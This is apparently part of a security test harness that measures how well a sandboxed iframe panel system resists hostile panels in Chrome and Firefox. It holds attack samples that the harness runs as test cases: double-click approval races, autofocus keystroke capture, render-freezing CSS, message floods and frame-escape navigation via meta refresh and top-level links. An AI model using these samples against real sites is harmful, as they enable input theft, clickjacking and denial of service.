  await step("double-click-approve", async () => { const out: any = {}; for (const [n, o] of [["armed-500ms", {}], ["control-no-delay", { armMs: 0 }]] as const) { await open(d, run("dc")); await mount(d, { html: askPanel }); await d.eval(`gate(${J(o)})`); await sleep(200); await d.click(300, 200, 1); await sleep(45); await d.click(300, 200, 1); await sleep(120); out[n] = await d.eval(`({opened:state.opened,approvals:state.approvals})`); } await open(d, run("dc2")); await mount(d, { html: askPanel }); await d.eval(`gate()`); await sleep(200); await d.click(300, 200); await sleep(650); await d.click(300, 200); await sleep(100); out["slow-real-approve"] = await d.eval(`({opened:state.opened,approvals:state.approvals})`); return out; });
  await step("inert-during-approval", async () => { const out: any = {}; for (const inert of [true, false]) { await open(d, run("in")); await mount(d, { html: `${GO}<button class="go" data-on-click="sneak">x</button><button data-ask="trade" style="" >a</button>`.replace(' style="" ', "") }); await d.eval(`(()=>{gate({inert:${inert},armMs:99999});state.frames[0].port.onmessage({data:{type:"ask",ask:"trade",trusted:true}});return 1})()`); await sleep(80); const before = await d.eval(`state.msgs.filter(m=>m.name==="sneak").length`); await d.click(50, 50); await sleep(120); out[inert ? "inert" : "control-not-inert"] = (await d.eval(`state.msgs.filter(m=>m.name==="sneak").length`)) - before; } return out; });
  await step("ask-burst", async () => { const out: any = {}; for (const [n, o] of [["one-open", {}], ["control-no-limit", { oneOpen: false, rate: 1e9, inert: false, armMs: 1e9 }]] as const) { await open(d, run("ab")); await mount(d, { html: askPanel, w: 150, h: 90 }); await d.eval(`gate(${J(o)})`); await sleep(150); for (let i = 0; i < 12; i++) { await d.click(75, 45); await sleep(15); } await sleep(150); out[n] = await d.eval(`({opened:state.opened,refused:state.refused})`); } await open(d, run("ab2")); await mount(d, { html: `<span>x</span>` }); await d.eval(`(()=>{gate();state.frames[0].port.onmessage({data:{type:"ask",ask:"trade"}});return 1})()`); out["no-trusted-flag"] = await d.eval(`({opened:state.opened,refused:state.refused})`); return out; });
  await step("autofocus", async () => { const out: any = {}; for (const [n, rm] of [["sandboxed", []], ["control-same-origin", ["sb-origin"]]] as const) { await open(d, run("af")); await d.click(775, 115); await sleep(60); await mount(d, { html: `<input autofocus data-on-input="stolen">`, rm }); await sleep(400); const has = await d.eval(`({hasFocus:document.hasFocus(),active:document.activeElement&&document.activeElement.tagName+":"+document.activeElement.id})`); await d.type("ab"); await sleep(120); const r: any = await results(d); out[n] = { ...has, appInputGot: r.keys, panelGot: r.msgs.filter((m: any) => m.name === "stolen").length }; } return out; });
  await step("contenteditable-typing", async () => { const out: any = {}; for (const [n, h] of [["contenteditable", `${GO}<div class="go" contenteditable data-on-click="c"></div>`], ["control-declared-input", `${GO}<input class="go" data-on-input="i">`]] as const) { await open(d, run("ce")); await mount(d, { html: h }); await sleep(150); await d.click(300, 200); await sleep(60); await d.type("ab"); await sleep(120); const r: any = await results(d); out[n] = r.msgs.filter((m: any) => m.type === "event" && m.name !== "c").length; } return out; });
  // Freezing
  const heavy = () => { let rows = ""; for (let i = 0; i < 12000; i++) rows += `<div class=r${i % 50}><span>${i}</span></div>`; return `<style>div:has(span:nth-last-child(1)):not(:has(b)) span{filter:blur(40px);box-shadow:0 0 200px 100px red;width:calc(1px + 1px)} @keyframes k{to{transform:rotate(1turn)}} span{animation:k .01s infinite}</style>` + rows; };
  const allowedMax = () => { let body = ""; const open_ = "<div class=\"n\">".repeat(60), close_ = "</div>".repeat(60); let nodes = 0; while (nodes < 4800) { body += open_ + "<span class=\"s\">x</span>" + close_; nodes += 62; } const css = `.n{display:flex;flex-wrap:wrap;width:calc(100% - 1px);padding:1px;box-shadow:0 0 64px 64px rgb(0,0,0),0 0 64px 64px rgb(1,1,1),0 0 64px 64px rgb(2,2,2);border-radius:50%;overflow:scroll;transform:rotate(3deg)} .s{box-shadow:0 0 64px 64px rgb(9,9,9);opacity:0.5} .n:hover{transform:rotate(4deg)}`; return `<style>${css}</style>${body}`; };
  await step("freeze", async () => {
    const am = allowedMax(); const chk = checkPanel(am); const out: any = { allowedPanelPassesCheck: chk.ok, reasons: chk.reasons.slice(0, 3), allowedBytes: am.length };
    for (const [n, h] of [["benign", GOOD.book], ["allowed-at-limits", chk.canonical ?? am], ["refused-heavy", heavy()]] as const) { const ts = []; for (let i = 0; i < 3; i++) { await open(d, run("fz")); ts.push(await d.eval(`freeze(${J(h)},{settle:1500})`)); } out[n] = ts; }
    await open(d, run("fzd")); await mount(d, { html: `<ul data-each="r"><li><span data-bind="p">-</span></li></ul>` }); await sleep(100);
    out["data-storm-2000-rows-x30"] = await d.eval(`(async()=>{let worst=0,last=performance.now(),go=true;const t=()=>{const n=performance.now();worst=Math.max(worst,n-last);last=n;if(go)setTimeout(t,4)};t();const rows=Array.from({length:2000},(_, i)=>({p:String(i)}));for(let i=0;i<30;i++){send({type:"data",values:{r:rows}});await new Promise(r=>setTimeout(r,16));}await new Promise(r=>setTimeout(r,500));go=false;return{worstMs:Math.round(worst)}})()`);
    return out;
  });
  // Bad logic
  await step("logic", async () => {
    await open(d, run("lg")); const T = (name: string, opts: any = {}, script: any[] = []) => d.eval(`logicTest(${J(name)},${J(b64(MODS[name]))},${J(opts)},${J(script)})`); const out: any = {};
    out.good = await T("good");
    out.badImport = await T("badImport"); out.badImport_control = await T("badImport", { extra: { checkImports: false, extraImports: true } });
    out.loop = await T("loop"); out.loop_control_no_kill = await T("loop", { kill: false, waitMs: 400 });
    out.startLoop = await T("startLoop"); out.startLoop_control_no_kill = await d.eval(`(async()=>{const l=new (eval("Logic"))({kill:false});const r=await Promise.race([l.start(Uint8Array.from(atob(${J(b64(MODS.startLoop))}),c=>c.charCodeAt(0))),new Promise(r=>setTimeout(()=>r("no reply after 600ms"),600))]);if(l.w)l.w.terminate();return r})()`);
    out.capped = await T("capped"); out.noMax_control = await T("noMax");
    out.floodData = await T("floodData", { timeMs: 2000 }); out.floodData_control = await T("floodData", { coalesce: false, timeMs: 2000 });
    out.floodAsk = await T("floodAsk", { timeMs: 2000 }); out.floodAsk_control = await T("floodAsk", { askRate: 1e9, timeMs: 2000 });
    out.bigMsg = await T("bigMsg"); out.garbage = await T("garbage"); out.oob = await T("oob");
    out.badType = await T("badType"); out.badType_control = await T("badType", { closed: false }); out.otherOrb = await T("otherOrb"); out.otherOrb_control = await T("otherOrb", { closed: false });
    out.crashLoop = await d.eval(`crashLoop(${J(b64(MODS.crash))})`);
    return out;
  });
}
async function parity(d: Driver) {
  const f = JSON.parse(readFileSync(out + "/fuzz.json", "utf8")); const sample: string[] = f.accepted; let diffs = 0; const ex: any[] = []; let n = 0;
  await open(d, `${d.name}.parity`); const walk = `const w=(n)=>n.nodeType===3?{t:n.data}:n.nodeType===8?{c:n.data}:{n:n.localName,ns:n.namespaceURI,a:[...n.attributes].map(a=>[a.name,a.value]).sort(),k:[...(n.content?n.content.childNodes:n.childNodes)].map(w)};`;
  for (let i = 0; i < sample.length; i += 100) {
    const batch = sample.slice(i, i + 100); const got = await d.eval(`(()=>{${walk}return ${J(batch)}.map(s=>[...new DOMParser().parseFromString("<!doctype html><html><head></head><body>"+s,"text/html").body.childNodes].map(w))})()`);
    batch.forEach((s, j) => { n++; const mine = J(treeOf(parseBody(s)).map(norm)), theirs = J(got[j].map(norm)); if (mine !== theirs) { diffs++; if (ex.length < 6) ex.push({ s, mine, theirs }); } });
  }
  R.parity[d.name] = { compared: n, differ: diffs, examples: ex }; log(`${d.name} parity: ${n} compared, ${diffs} differ ${J(ex[0] ?? null).slice(0, 300)}`); await save();
}
const norm = (x: any): any => (x.k ? { ...x, a: [...x.a].map((p: any) => [p[0], p[1]]).sort(), k: x.k.map(norm) } : x);
async function dnsScan(d: Driver) { await sleep(200); let txt = ""; try { txt = readFileSync(d.netlog, "utf8"); } catch {} const res: any = {}; for (const [k, v] of Object.entries(R.generic[d.name] ?? {}) as any) if (v.ev === "dns") for (const r of v.rows) res[k + "." + r.label] = r.dns ? { inLog: txt.includes(r.dns), lines: txt.split("\n").filter((l) => l.includes(r.dns)).slice(0, 2).map((l) => l.slice(0, 260)) } : null; let chromeDoc: any = null; R.dns ??= {}; R.dns[d.name] = { perMode: res, logBytes: txt.length, ctlDoc: chromeDoc }; log(`${d.name} dns: ${J(res)} log=${txt.length}`); await save(); }

if (part === "extra") {
  for (const name of only) { const d = await (name === "chrome" ? chrome : firefox)(`${out}/${name}-extra`, false); const E: any = (R.custom[name] = {}); log("--- " + d.version);
    const run = (n: string) => `${name}.${n}.${Math.random().toString(36).slice(2, 7)}`;
    E.autofocus = {}; for (const [n, rm, prefocus] of [["sandboxed,nothing-focused", [], false], ["same-origin,nothing-focused", ["sb-origin"], false], ["same-origin+nosandbox-plain,nothing-focused", null, false], ["sandboxed,app-focused", [], true]] as const) { await open(d, run("af")); if (prefocus) await d.click(775, 115); else await d.click(950, 600); await sleep(60); await mount(d, rm === null ? { html: `<input autofocus data-on-input="stolen">`, plain: true } : { html: `<input autofocus data-on-input="stolen">`, rm }); await sleep(700); const a = await d.eval(`({hasFocus:document.hasFocus(),active:document.activeElement&&document.activeElement.tagName})`); await d.type("ab"); await sleep(250); const r: any = await results(d); E.autofocus[n] = { ...a, appInputGot: r.keys, panelGot: r.msgs.filter((m: any) => m.name === "stolen").length }; }
    log(name + " autofocus " + J(E.autofocus));
    const mk = (depth: number, shadow: string, radius: boolean, nodes = 4800) => { const o = "<div class=\"n\">".repeat(depth), c = "</div>".repeat(depth); let body = "", k = 0; while (k < nodes) { body += o + "<span class=\"s\">x</span>" + c; k += depth + 2; } const css = `.n{display:flex;flex-wrap:wrap;width:calc(100% - 1px);padding:1px;${shadow ? `box-shadow:${shadow};` : ""}${radius ? "border-radius:50%;" : ""}overflow:scroll;transform:rotate(3deg)} .s{${shadow ? `box-shadow:${shadow};` : ""}opacity:0.5}`; const r = checkPanel(`<style>${css}</style>${body}`); if (!r.ok) throw new Error(J(r.reasons.slice(0, 2))); return r.canonical!; };
    const S3 = "0 0 64px 64px rgb(0,0,0),0 0 64px 64px rgb(1,1,1),0 0 64px 64px rgb(2,2,2)", S1 = "0 0 16px 4px rgb(0,0,0)";
    const variants: Record<string, string> = { benign: GOOD.book, "limits:d60,3shadows64,radius": mk(60, S3, true), "d60,1shadow16": mk(60, S1, false), "d60,noshadow": mk(60, "", false), "d16,3shadows64,radius": mk(16, S3, true), "d4,3shadows64,radius": mk(4, S3, true), "d60,3shadows64,radius,1000nodes": mk(60, S3, true, 1000) };
    E.freeze = {}; for (const [n, h] of Object.entries(variants)) { const ts = []; for (let i = 0; i < 5; i++) { await open(d, run("fz")); ts.push((await d.eval(`freeze(${J(h)},{settle:1200})`)).worstMs); } ts.sort((a: number, b: number) => a - b); E.freeze[n] = { median: ts[2], worst: ts[4] }; log(`${name} freeze ${n} ${J(E.freeze[n])}`); await save(); }
    panels.lim = variants["limits:d60,3shadows64,radius"]; panels.ben = GOOD.book; E.freezeCrossSite = {};
    for (const id of ["ben", "lim"]) { const ts = []; for (let i = 0; i < 5; i++) { await d.goto(`${APP}/app?guard=x&run=${run("cs")}`); await sleep(400); for (let k = 0; k < 40 && !(await d.eval(`window.ready===true`).catch(() => false)); k++) await sleep(50); ts.push((await d.eval(`(async()=>{let worst=0,last=performance.now(),go=true;const t=()=>{const n=performance.now();worst=Math.max(worst,n-last);last=n;if(go)setTimeout(t,4)};t();const f=document.createElement("iframe");f.setAttribute("sandbox","allow-scripts");f.src=${J(`${REMX}/panel?id=${id}`)};f.style.cssText="position:absolute;left:0;top:0;width:600px;height:400px;border:0";document.body.append(f);await new Promise(r=>{f.onload=r;setTimeout(r,3000)});await new Promise(r=>setTimeout(r,1200));go=false;return Math.round(worst)})()`))); } ts.sort((a: number, b: number) => a - b); E.freezeCrossSite[id] = { median: ts[2], worst: ts[4] }; log(`${name} crossSiteFrame ${id} ${J(E.freezeCrossSite[id])}`); await save(); }
    await open(d, run("xs")); const esc = await d.goto(`${APP}/app?guard=x&run=${run("xs2")}`); await sleep(400);
    await d.close(); }
  log("DONE"); process.exit(0);
}
if (part === "xsite") {
  const res: any = (R.xsite = {});
  for (const name of only) { const d = await (name === "chrome" ? chrome : firefox)(`${out}/${name}-xsite`, false); R.meta[name] = d.version; const held: string[] = [], firedList: any = {}; res[name] = { firedList, held };
    for (const c of CASES) { const run = `${name}.x.${c.id}`; const ctx = ctxFor(run); const t0 = tcp; panels[run] = c.html(ctx); await d.goto(`${APP}/app?guard=x&run=${encodeURIComponent(run)}`); for (let i = 0; i < 200; i++) { try { if (await d.eval(`location.search.includes(${J(encodeURIComponent(run))}) && window.ready === true`)) break; } catch {} await sleep(25); }
      await d.eval(`mount({src:${J(`${REMX}/panel/${encodeURIComponent(run)}`)}}).then(()=>1)`); await sleep(200); if (c.click) await d.click(300, 200); await sleep(1000); const r: any = await results(d); await d.reset(); const ev = { hits: hits[run] ?? [], ran: r.ran ?? [], moved: r.moved && !String(r.moved).includes("/app?") ? r.moved : null, tcp: tcp - t0, loads: r.loads }; if (ev.hits.length || ev.ran.length || ev.moved || ev.tcp) firedList[c.id] = ev; else held.push(c.id); if (r.loads > 1) (res[name].twoLoads ??= []).push(c.id); }
    log(`${name} xsite: ${held.length} held, fired ${J(firedList)} twoLoads=${J(res[name].twoLoads)}`);
    for (const [id, html] of [["same-host-other-path", `<meta http-equiv="refresh" content="0;url=${REMX}/escape?run=${name}.x.path">`], ["same-host-other-panel", `<meta http-equiv="refresh" content="0;url=${REMX}/panel/other">`]] as const) { const run = `${name}.x.${id}`; panels[run] = html; await d.goto(`${APP}/app?guard=x&run=${encodeURIComponent(run)}`); await sleep(500); await d.eval(`mount({src:${J(`${REMX}/panel/${encodeURIComponent(run)}`)}}).then(()=>1)`); await sleep(1200); const r: any = await results(d); res[name][id] = { loads: r.loads, hits: hits[`${name}.x.path`] ?? [], ran: r.ran }; log(`${name} ${id}: ${J(res[name][id])}`); }
    const chk = checkPanel(`${GO}<button class="go" data-on-click="buy">x</button><span data-bind="total">-</span>`); const run = `${name}.x.good`; panels[run] = chk.canonical!; await d.goto(`${APP}/app?guard=x&run=${run}`); await sleep(500); await d.eval(`mount({src:${J(`${REMX}/panel/${run}`)}}).then(()=>1)`); await sleep(200); await d.eval(`send({type:"data",values:{total:"ok"}})`); await sleep(100); const pk = await d.eval(`peek("[data-bind=total]")`); await d.click(300, 200); await sleep(200); const rr: any = await results(d); res[name].good = { shown: pk, events: rr.msgs.filter((m: any) => m.type === "event") }; log(`${name} good: ${J(res[name].good)}`);
    await d.close(); await save(); }
  log("DONE"); process.exit(0);
}
if (part === "xclick") {
  for (const name of only) { const d = await (name === "chrome" ? chrome : firefox)(`${out}/${name}-xc`, false); const out2: any = {};
    const chk = checkPanel(`${GO}<button class="go" data-on-click="buy">x</button>`);
    for (let i = 0; i < 4; i++) { const run = `${name}.xc.${i}`; panels[run] = chk.canonical!; await d.goto(`${APP}/app?guard=x&run=${run}`); await sleep(500); await d.eval(`mount({src:${J(`${REMX}/panel/${run}`)}}).then(()=>1)`); await sleep(i * 500 + 200); await d.click(300, 200); await sleep(700); const rr: any = await results(d); out2["wait" + (i * 500 + 200)] = { ev: rr.msgs.filter((m: any) => m.type === "event").length, n: rr.msgs.length }; }
    for (const [id, html] of [["link-click", (c: Ctx) => `${GO}<a class="go" href="${c.E()}">x</a>`], ["top-link", (c: Ctx) => `${GO}<a class="go" target="_top" href="${c.E()}">x</a>`], ["onclick", (c: Ctx) => `${GO}<button class="go" onclick="${c.J()}">x</button>`]] as const) for (const guard of ["x", "0"]) { const run = `${name}.xc.${id}.${guard}`; const ctx = ctxFor(run); panels[run] = html(ctx); await d.goto(`${APP}/app?guard=${guard}&run=${encodeURIComponent(run)}`); await sleep(500); await d.eval(`mount({src:${J(`${REMX}/panel/${encodeURIComponent(run)}`)}}).then(()=>1)`); await sleep(1000); await d.click(300, 200); await sleep(1000); const r: any = await results(d); out2[id + ".guard=" + guard] = { hits: hits[run] ?? [], loads: r.loads, ran: r.ran, moved: r.moved }; }
    log(name + " " + J(out2)); await d.close(); }
  process.exit(0);
}
if (part === "dbg") {
  const d = await (only[0] === "chrome" ? chrome : firefox)(`${out}/${only[0]}-dbg`);
  const DBG = `<script>for(const t of ["mousedown","click"])addEventListener(t,e=>parent.postMessage({ran:t+":"+e.target.tagName+":"+e.isTrusted},"*"),true)</script>`;
  for (const guard of [1, 0]) for (const [n, html] of [["btn", `${GO}${DBG}<button class="go" data-on-click="buy">x</button>`], ["a", `${GO}${DBG}<a class="go" href="#x">x</a>`]] as const) {
    const run = `dbg${guard}${n}`; await open(d, run, guard); await mount(d, { html, rm: ["script"] }); await sleep(200);
    console.log(run, "before", await d.eval(`({el:document.elementFromPoint(300,200).tagName,focus:document.hasFocus(),ready:state.msgs,loads:state.loads, rect:state.frames[0].f.getBoundingClientRect()})`));
    await d.click(300, 200); await sleep(300); console.log(run, "after", await d.eval(`results()`));
  }
  await d.close(); process.exit(0);
}
R.meta = { started: new Date().toISOString() }; checkRows(); await save();
for (const name of only) {
  const d = await (name === "chrome" ? chrome : firefox)(`${out}/${name}-${part}`, part === "generic"); R.meta[name] = d.version; log(`--- ${d.version}`);
  if (part === "all" || part === "generic") await generic(d);
  if (part === "all" || part === "custom") { await custom(d); await parity(d); }
  // plain-document control for DNS: a top-level page, no frame at all
  if (part === "all" || part === "generic") { const host = `u0-doc-${name}.example.com`; await d.goto(`data:text/html,<!doctype html><link rel=dns-prefetch href=//${host}>`); await sleep(100); await d.goto(`${APP}/favicon.ico`); await sleep(100); (R.dnsDocHost ??= {})[name] = host; }
  await d.close(); if (part === "all" || part === "generic") { await dnsScan(d); try { (R.dns[name] as any).ctlDoc = readFileSync(d.netlog, "utf8").includes(R.dnsDocHost[name]); } catch {} }
  await save();
}
log("DONE"); process.exit(0);
```
